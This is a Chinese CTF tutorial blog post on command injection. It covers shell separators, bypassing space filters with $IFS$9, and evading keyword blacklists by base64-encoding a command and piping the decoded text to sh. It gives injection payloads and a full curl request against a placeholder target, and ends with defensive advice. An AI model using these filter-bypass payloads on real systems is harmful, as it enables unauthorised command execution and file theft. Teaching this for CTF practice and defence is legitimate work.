---
title: 命令注入基础：分隔符、$IFS 与过滤绕过
date: 2026-10-25 09:00:00
updated: 2026-10-28 20:30:00
categories:
  - CTF
  - Web
  - 命令注入
tags:
  - 命令注入
  - 命令执行
  - $IFS
  - 空格绕过
  - base64 编码
  - 入门基础
description: 命令注入的通用知识：漏洞是怎么产生的、shell 的几种分隔符、空格被过滤时用 $IFS 顶上、关键字被过滤时怎么换等价写法，附完整流程速查与常见问题。
difficulty: 入门
topic: 命令注入
series: 命令注入
series_order: 0
guide:
  - id: command-injection
    heading: "命令注入是怎么产生的"
  - id: space-bypass
    heading: "空格被过滤了怎么办：$IFS"
  - id: keyword-bypass
    heading: "关键字被过滤了怎么办：换个表达方式"
  - id: base64-command
    heading: "关键字被过滤了怎么办：换个表达方式"
permalink: 2026/10/25/web-knowledge-command-injection-basics/
---

{% note primary %}
**一分钟速览**

- **难度**：入门
- **考点**：命令注入、空格过滤绕过、关键字过滤绕过、base64 编码
- **代表题关键**：用 `$IFS$9` 解决空格，用 base64 让请求里不出现 `flag`
- **一句话思路**：`echo <base64> | base64 -d | sh`，把整条命令藏进编码里
{% endnote %}

{% note info %}
**阅读说明**

- **前置知识**：HTTP GET 请求、Linux 常见命令（`ping`、`ls`、`cat`）、shell 基础
- **环境**：CTF 靶场。文中的靶场地址是当时的临时环境，现在多半已失效，请换成自己的靶场或本地环境。
- 本文所有测试仅用于**授权靶场和教学**，请勿对未授权的站点进行任何测试。
{% endnote %}

{% note default %}
**做题路线**

`找注入点` → `确认分隔符` → `摸黑名单` → `解决空格` → `解决关键字` → `编码兜底` → `读 flag`
{% endnote %}

## 命令注入是怎么产生的

后端把用户输入直接拼进了一条系统命令里，例如：

```php
$ip = $_GET['ip'];
$a = shell_exec("ping -c 4 " . $ip);
echo $a;
```

正常输入 `127.0.0.1` 时执行：

```sh
ping -c 4 127.0.0.1
```

但只要输入里带上 shell 的分隔符，后面的内容就会被当成**另一条命令**：

```sh
ping -c 4 127.0.0.1; ls
```

| 用户输入 | 拼出来的命令 | 实际执行 |
| --- | --- | --- |
| `127.0.0.1` | `ping -c 4 127.0.0.1` | 只 ping |
| `127.0.0.1;ls` | `ping -c 4 127.0.0.1;ls` | ping + 列目录 |
| `127.0.0.1;cat flag.php` | `ping -c 4 127.0.0.1;cat flag.php` | ping + 读文件 |

这就是命令注入。和 SQL 注入一样，本质是**用户输入越界，从数据变成了代码**；区别只是“解释器”从数据库换成了 shell。

> 一句话记：**看到参数被拼进命令，就先试分隔符。**

## shell 的几种分隔符

| 写法 | 含义 | 示例 |
| --- | --- | --- |
| `;` | 顺序执行，前一条成功与否都继续 | `127.0.0.1;id` |
| `\|` | 管道，前一条的输出作为后一条的输入 | `127.0.0.1\|id` |
| `&&` | 前一条成功才执行后一条 | `127.0.0.1&&id` |
| `\|\|` | 前一条失败才执行后一条 | `127.0.0.1\|\|id` |
| `` `cmd` `` | 命令替换，先执行再把结果替换进来 | `` ping `id` `` |
| `$()` | 同命令替换 | `ping $(id)` |

{% note info %}
本题的符号黑名单里有 `&`，但**没有** `;` 和 `|`，所以从 `;` 入手。
{% endnote %}

## 空格被过滤了怎么办：$IFS

shell 里有一个内部变量 `$IFS`（Internal Field Separator），默认值就是空格、Tab 和换行。所以：

```sh
cat$IFS$9flag.php
```

在 shell 看来等价于：

```sh
cat flag.php
```

为什么常见写法是 `$IFS$9`？因为变量名由字母、数字、下划线组成。把三种写法放在一起对比就清楚了：

| 写法 | shell 怎么理解 | 结果 |
| --- | --- | --- |
| `cat$IFS$9flag.php` | `cat` + 空格 + `flag.php` | {% label success@正确 %} |
| `cat$IFSflag.php` | 变量名变成 `IFSflag`，展开为空 | {% label danger@空格消失 %} |
| `cat$IFS$9 flag.php` | `$9` 后面还有一个真实空格 | {% label warning@空格被过滤 %} |

`$9` 是一个不存在的第 9 个位置参数，展开为空字符串，作用只是**切断变量名**，让 `$IFS` 和后面的字符分开。所以 `$IFS$9` 等价于“一个空格”。

{% note success %}
**记忆技巧**：`$IFS` 负责产生空格，`$9` 负责把变量名截断。两个一起用，就是“一个安全的空格”。
{% endnote %}

## 关键字被过滤了怎么办：换个表达方式

黑名单过滤（`preg_match` 匹配 `flag`、`bash` 之类）通常只看**原始字符串**。绕过的基本思路是：**让请求里不出现关键字，但让执行时出现。**

| 思路 | 做法 | 本题是否可用 |
| --- | --- | --- |
| 大小写 | `FLAG`、`Flag` | ❌ 能绕正则，但 Linux 文件名区分大小写，`FLAG.php` 不存在 |
| 变量拼接 | `a=f;b=lag` | ❌ 被顺序敏感的正则拦住 |
| 命令替换 | `` `ls` `` 展开文件名 | 思路可用，但输出不精确 |
| 通配符 | `fla?.php`、`fla*g.php` | ❌ `?`、`*` 在黑名单 |
| **编码** | 整条命令 base64 | ✅ 最通用、最稳 |

本题最终走的是最后一条：**把整条命令做 base64，交给服务器解码执行。**

## 完整流程速查表

| 步骤 | 目的 | 操作 |
| --- | --- | --- |
| 1 | 确认功能 | `?ip=127.0.0.1`，看是否执行 ping |
| 2 | 确认注入 | `?ip=127.0.0.1;ls`，找可用分隔符 |
| 3 | 摸黑名单 | 逐个发空格、符号、关键字，读报错 |
| 4 | 还原过滤顺序 | 一次命中多条规则，看先报哪个 |
| 5 | 解决空格 | `$IFS` / `$IFS$9` |
| 6 | 解决关键字 | base64 编码整条命令 |
| 7 | 搭建执行链 | `echo <b64> \| base64 -d \| sh` |
| 8 | 读文件 | `cat flag.php` |

{% note default %}
**常用小抄**

```text
cat flag.php  →  Y2F0IGZsYWcucGhw
```
{% endnote %}

## 新手常见问题

{% note info **Q1：URL 里的 `;`、`|`、`$` 需要编码吗？** %}
浏览器地址栏通常会自动编码，但用 curl、Burp 时建议显式处理：`;`→`%3B`、`|`→`%7C`、`$`→`%24`、空格→`%20`。用 curl 的 `--data-urlencode` 最省心：

```bash
curl -G 'http://target/' --data-urlencode 'ip=127.0.0.1;echo$IFS$9Y2F0IGZsYWcucGhw|base64$IFS$9-d|sh'
```
{% endnote %}

{% note info **Q2：我在 curl 里写 `$IFS`，发出去却变成空了？** %}
因为 `$IFS` 被**本地**的 shell 展开了。URL 要用单引号包住，或者对 `$` 做转义：

```bash
curl 'http://target/?ip=127.0.0.1;echo$IFS$9...'   # 正确
curl "http://target/?ip=127.0.0.1;echo$IFS$9..."    # 错误，双引号会展开
```
{% endnote %}

{% note info **Q3：为什么 `echo flag` 报的是空格错，`echo$IFS$9flag` 才报 flag 错？** %}
因为源码里的检查有顺序：先符号、再空格、再 `bash`、最后 `flag`。只要前面命中，后面的规则就不看了。
{% endnote %}

{% note info **Q4：我把 `flag` 拆成 `a=f;b=lag` 为什么还是被拦？** %}
第 4 条正则是 `/.*f.*l.*a.*g.*/`，检查的是**原始输入字符串**，不要求连续。`a=f;b=lag` 里 f、l、a、g 恰好按顺序出现，照样命中。这也解释了为什么单纯拼变量在这里无效。
{% endnote %}

{% note info **Q5：`$IFS$9` 里的 `$9` 能不能省？** %}
要看后面跟什么。`base64$IFS-d` 可以省，因为 `-` 不是变量名字符，会自然断开；但 `echo$IFS$9Y2F0...` 不能省，否则 `IFSY2F0...` 会被当成一个变量名。**保险起见，一律写 `$IFS$9`。**
{% endnote %}

{% note info **Q6：为什么用 `sh` 不用 `bash`？** %}
源码里过滤了字符串 `bash`。`sh` 不在黑名单里，而且足够执行 `cat`。
{% endnote %}

{% note info **Q7：`base64 -d` 解码出来为什么能执行？** %}
因为后面接了 `| sh`。管道把解码后的文本送到 `sh` 的标准输入，`sh` 会把读到的内容当命令执行。单独 `base64 -d` 只是打印，不会执行。
{% endnote %}

{% note info **Q8：这个 payload 换个环境还能用吗？** %}
思路通用，细节要重新摸。不同题目过滤的符号、关键字不同：有的禁 `;`，有的禁 `$`，有的把 `base64` 也禁了。步骤永远是：**先摸清黑名单，再找等价写法，最后用编码兜底。**
{% endnote %}

{% note info **Q9：靶场地址打不开了？** %}
在线靶场地址是临时分配的，过期失效很正常。可以在本地搭一个带命令注入的练习环境，payload 思路不变。
{% endnote %}

## 顺手聊聊怎么防

命令注入最难防的地方在于：黑名单永远有遗漏。真正靠谱的做法是不让用户输入进入 shell。

| 优先级 | 措施 | 说明 |
| --- | --- | --- |
| ★★★ | **能用 API 就别用 shell** | 执行 ping 可以用现成的库，而不是 `shell_exec("ping ...")` |
| ★★★ | **参数不要过 shell** | `proc_open` 用数组传参，或 `escapeshellarg()` 逐个转义 |
| ★★★ | **严格白名单校验** | 这个场景里输入应该是一个 IP |
| ★★☆ | **黑名单只当兜底** | 禁了空格还有 `$IFS`，禁了关键字还有 base64 |
| ★★☆ | **降低权限** | Web 进程单独建用户，`disable_functions` 关掉 `shell_exec`、`system`、`exec` 等 |
| ★☆☆ | **不要回显命令输出和报错** | 报错和 ping 回显等于把规则告诉攻击者 |

必须调外部命令时，可以这样写：

```php
$ip = escapeshellarg($_GET['ip']);
$a = shell_exec("ping -c 4 " . $ip);
```

或者直接做白名单校验：

```php
if (!filter_var($ip, FILTER_VALIDATE_IP)) {
    exit('invalid ip');
}
```

{% note success %}
**一条原则**：用户输入可以是参数，但永远不该成为命令的一部分。黑名单只是补丁，白名单和“不过 shell”才是正解。
{% endnote %}

